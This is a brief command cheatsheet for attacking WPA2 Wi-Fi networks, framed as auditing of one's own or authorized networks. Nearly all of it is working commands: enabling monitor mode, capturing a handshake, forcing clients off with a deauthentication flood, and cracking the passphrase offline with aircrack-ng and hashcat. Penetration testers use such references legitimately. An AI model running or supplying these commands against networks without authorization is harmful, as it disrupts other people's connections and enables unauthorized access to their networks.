# Cheatsheet — Wireless (Wi-Fi) Auditing. Your OWN network / authorized only.
```bash
export IFACE=wlan0
```
## Monitor mode
```bash
sudo airmon-ng start $IFACE            # creates wlan0mon
sudo airodump-ng wlan0mon              # list APs + channels
```
## Capture a WPA2 handshake
```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF wlan0mon   # forces reconnection
```
## Crack it offline
```bash
aircrack-ng -w /usr/share/wordlists/rockyou.txt cap-01.cap
hcxpcapngtool -o hash.hc22000 cap-01.cap ; hashcat -m 22000 hash.hc22000 rockyou.txt
```
> Only ever test networks you own or are explicitly authorized to assess.
